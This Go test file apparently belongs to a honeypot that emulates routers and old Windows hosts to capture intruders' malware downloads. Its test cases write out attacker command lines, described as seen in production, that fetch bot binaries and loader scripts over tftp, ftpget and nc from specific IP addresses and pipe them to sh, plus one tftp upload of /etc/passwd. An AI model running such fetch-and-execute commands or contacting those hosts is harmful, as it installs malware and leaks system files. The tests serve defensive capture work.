package holodeck

import (
	"context"
	"io"
	"net"
	"net/url"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/env/netlinkgpon"
	"github.com/tstromberg/confuSSHion/pkg/env/windows11"
	"github.com/tstromberg/confuSSHion/pkg/fetch"
	"github.com/tstromberg/confuSSHion/pkg/store"
)

const botScript = "#!/bin/sh\necho stage-$((40+2)) # the payload the server sends\n"

// fakeDownloader answers Download with body and err for the files it has.
type fakeDownloader struct {
	fakeServer

	err    error
	files  map[string]string
	mu     sync.Mutex
	wanted []string
}

func (f *fakeDownloader) Download(_ context.Context, rawURL string) (*fetch.Response, error) {
	f.mu.Lock()
	f.wanted = append(f.wanted, rawURL)
	f.mu.Unlock()
	u, err := url.Parse(rawURL)
	if err != nil {
		return nil, err
	}
	body, ok := f.files[u.Path]
	if !ok {
		return &fetch.Response{}, &fetch.TFTPError{Code: 1, Message: "File not found"}
	}
	u.User = nil
	return &fetch.Response{URL: u.String(), Body: []byte(body), Code: 200, Status: "complete"}, f.err
}

func TestParseDownload(t *testing.T) {
	for _, tt := range []struct{ cmd, url, local string }{
		// Command lines seen in production.
		{"tftp -g -r bot_arm5.u -l t.u 196.251.102.78", "tftp://196.251.102.78/bot_arm5.u", "t.u"},
		{"tftp -g 103.153.68.126 -r tftp.sh -l-", "tftp://103.153.68.126/tftp.sh", "-"},
		{"tftp 80.94.92.69 -g -r loader.sh -l loader.sh", "tftp://80.94.92.69/loader.sh", "loader.sh"},
		{"tftp -g -r loader.sh 80.94.92.69", "tftp://80.94.92.69/loader.sh", "loader.sh"},
		{"tftp -g -r bot.x86 bbos.1337.cx 6969", "tftp://bbos.1337.cx:6969/bot.x86", "bot.x86"},
		{"tftp 163.61.182.146 -c get bash.sh", "tftp://163.61.182.146/bash.sh", "bash.sh"},
		{"tftp -r bash2.sh -g 163.61.182.146", "tftp://163.61.182.146/bash2.sh", "bash2.sh"},
		{"ftpget 103.153.68.126 ftpget.sh ftpget.sh", "ftp://103.153.68.126/ftpget.sh", "ftpget.sh"},
		{"ftpget 185.93.89.72 f ftpget", "ftp://185.93.89.72/ftpget", "f"},
		// Other forms the programs take.
		{"tftp -i 196.251.102.78 GET a.exe b.exe", "tftp://196.251.102.78/a.exe", "b.exe"},
		{"tftp -gl /tmp/x -r/srv/a.sh 196.251.102.78 69", "tftp://196.251.102.78//srv/a.sh", "/tmp/x"},
		{"ftpget -v -u bot -p secret -P 2121 196.251.102.78 x dir/x", "ftp://bot:secret@196.251.102.78:2121/dir/x", "x"},
		{"ftpget -cvubot --password=pw 196.251.102.78 x", "ftp://bot:pw@196.251.102.78/x", "x"},
		// Not downloads.
		{"tftp -p -l /etc/passwd 196.251.102.78", "", ""},
		{"tftp 196.251.102.78 -c put x", "", ""},
		{"tftp 196.251.102.78", "", ""},
		{"tftp -g -r x", "", ""},
		{"tftp -g 196.251.102.78 -r", "", ""},
		{"tftp -g -r x 196.251.102.78 99999", "", ""},
		{"ftpget 196.251.102.78", "", ""},
		{"ftpget -u", "", ""},
	} {
		argv := strings.Fields(tt.cmd)
		var d download
		var ok bool
		if argv[0] == "tftp" {
			d, _, ok = parseTFTP(argv[1:])
		} else {
			d, ok = parseFTPGet(argv[1:])
		}
		if ok != (tt.url != "") || (ok && (d.url.String() != tt.url || d.local != tt.local)) {
			t.Errorf("%q = %q to %q, %v, want %q to %q", tt.cmd, d.url.String(), d.local, ok, tt.url, tt.local)
		}
	}
}

// newDownloadDeck returns a BusyBox router whose downloads srv answers.
func newDownloadDeck(t *testing.T, srv *fakeDownloader) (*Holodeck, *[]sample) {
	t.Helper()
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() }) //nolint:errcheck // test cleanup
	router, err := netlinkgpon.New(nil, netlinkgpon.Config{})
	if err != nil {
		t.Fatal(err)
	}
	var mu sync.Mutex
	var samples []sample
	h := New(Config{Store: st, Env: router, Net: srv, OnSample: func(p, u string, _, data []byte) {
		mu.Lock()
		defer mu.Unlock()
		samples = append(samples, sample{p, u, string(data)})
	}})
	return h, &samples
}

// sampleOps returns how each sample of the session res was recorded.
func sampleOps(t *testing.T, h *Holodeck, res ExecResult) []string {
	t.Helper()
	refs, err := h.store.ListSampleRefsBySession(t.Context(), res.SID)
	if err != nil {
		t.Fatal(err)
	}
	var ops []string
	for _, r := range refs {
		ops = append(ops, r.Op+" "+r.Path)
	}
	return ops
}

func TestTFTPRuns(t *testing.T) {
	for _, tt := range []struct{ cmd, stdout, stderr string }{
		{"cd /tmp; tftp -g -r bot.sh -l x.sh 196.251.102.78 && sh x.sh", "stage-42\n", ""},
		{"busybox tftp -g 196.251.102.78 -r bot.sh -l- | sh", "stage-42\n", ""},
		{"tftp -g -r gone.sh 196.251.102.78; echo rc=$?", "rc=1\n", "tftp: server error: (1) File not found\n"},
	} {
		srv := &fakeDownloader{files: map[string]string{"/bot.sh": botScript}}
		h, samples := newDownloadDeck(t, srv)
		res := execNC(t, h, tt.cmd)
		h.WaitURLFetches()
		if res.Stdout != tt.stdout || res.Stderr != tt.stderr {
			t.Errorf("%q = %q %q, want %q %q", tt.cmd, res.Stdout, res.Stderr, tt.stdout, tt.stderr)
		}
		if len(srv.wanted) != 1 {
			t.Errorf("%q asked for %q, want one download", tt.cmd, srv.wanted)
		}
		if tt.stderr == "" && !slices.Contains(*samples, sample{(*samples)[0].path, "tftp://196.251.102.78/bot.sh", botScript}) {
			t.Errorf("%q samples = %+v", tt.cmd, *samples)
		}
	}
}

// TestTFTPCutShort checks that part of a file is kept as a partial sample,
// and not left for the intruder's script to run.
func TestTFTPCutShort(t *testing.T) {
	srv := &fakeDownloader{files: map[string]string{"/bot.sh": botScript}, err: context.DeadlineExceeded}
	h, samples := newDownloadDeck(t, srv)
	res := execNC(t, h, "cd /tmp; tftp -g -r bot.sh 196.251.102.78; ls bot.sh")
	if !strings.Contains(res.Stderr, "tftp: timeout\n") || !strings.Contains(res.Stderr, "No such file") {
		t.Errorf("stderr = %q", res.Stderr)
	}
	if ops := sampleOps(t, h, res); !slices.Equal(ops, []string{"partial /tmp/bot.sh"}) || len(*samples) != 1 {
		t.Errorf("recorded %q, samples %+v", ops, *samples)
	}
}

// TestDownloadHarvest checks that files are fetched for a persona that has
// neither tftp nor ftpget, which still answers that it lacks them.
func TestDownloadHarvest(t *testing.T) {
	srv := &fakeDownloader{files: map[string]string{"/tftp.sh": botScript, "/ftpget.sh": botScript + "# ftp\n"}}
	h, samples := newDownloadDeck(t, srv)
	nt4, err := windows11.NewNT40(nil, windows11.Config{})
	if err != nil {
		t.Fatal(err)
	}
	h.env = nt4
	res := execNC(t, h, "busybox tftp -g 103.153.68.126 -r tftp.sh -l- | sh; busybox ftpget 103.153.68.126 ftpget.sh ftpget.sh && sh ftpget.sh; tftp -g -r x 10.0.0.1")
	h.WaitURLFetches()
	if !strings.Contains(res.Stderr, "not recognized") {
		t.Errorf("stderr = %q", res.Stderr)
	}
	slices.Sort(srv.wanted)
	if !slices.Equal(srv.wanted, []string{"ftp://103.153.68.126/ftpget.sh", "tftp://103.153.68.126/tftp.sh"}) || len(*samples) != 2 {
		t.Errorf("fetched %q, samples %+v", srv.wanted, *samples)
	}
}

// TestNetcatSendsInput checks that nc sends the input it was given before
// reading the payload a server holds back until it is asked.
func TestNetcatSendsInput(t *testing.T) {
	for _, cmd := range []string{
		`printf 'GET /x\r\n' | nc 185.221.64.112 4545 | sh`,
		`printf 'GET /x\r\n' >/tmp/q; nc 185.221.64.112 4545 </tmp/q | sh`,
	} {
		asked := make(chan string, 1)
		srv := &fakeServer{serve: func(c net.Conn) {
			buf := make([]byte, 64)
			_ = c.SetReadDeadline(time.Now().Add(2 * time.Second)) //nolint:errcheck // a failed deadline fails the read
			n, _ := c.Read(buf)                                    //nolint:errcheck // the test checks what arrived
			asked <- string(buf[:n])
			if n > 0 {
				_, _ = io.WriteString(c, botScript) //nolint:errcheck // test server
			}
		}}
		h, _ := newNetcatDeck(t, srv)
		if res := execNC(t, h, cmd); res.Stdout != "stage-42\n" {
			t.Errorf("%q = %q %q", cmd, res.Stdout, res.Stderr)
		}
		if got := <-asked; got != "GET /x\r\n" {
			t.Errorf("%q sent %q", cmd, got)
		}
	}
}

// TestNetcatCutShort checks that a payload cut off by a lost connection is
// partial, also under su, and one the server finished is not.
func TestNetcatCutShort(t *testing.T) {
	for _, tt := range []struct {
		cmd, op string
		reset   bool
	}{
		{"nc 185.221.64.112 4545", store.OpPartial, true},
		{"su -c 'nc 185.221.64.112 4545' root", store.OpPartial, true},
		{"nc 185.221.64.112 4545", "write", false},
	} {
		srv := &fakeServer{serve: func(c net.Conn) {
			_, _ = io.WriteString(c, botScript) //nolint:errcheck // test server
			if tt.reset {
				time.Sleep(100 * time.Millisecond) // let it be read first
				_ = c.(*net.TCPConn).SetLinger(0)  //nolint:errcheck // closing now resets
			}
		}}
		h, _ := newNetcatDeck(t, srv)
		res := execNC(t, h, tt.cmd)
		if ops := sampleOps(t, h, res); !slices.Equal(ops, []string{tt.op + " /dev/tcp/185.221.64.112/4545"}) {
			t.Errorf("%q, reset %v: recorded %q, want %s", tt.cmd, tt.reset, ops, tt.op)
		}
	}
}
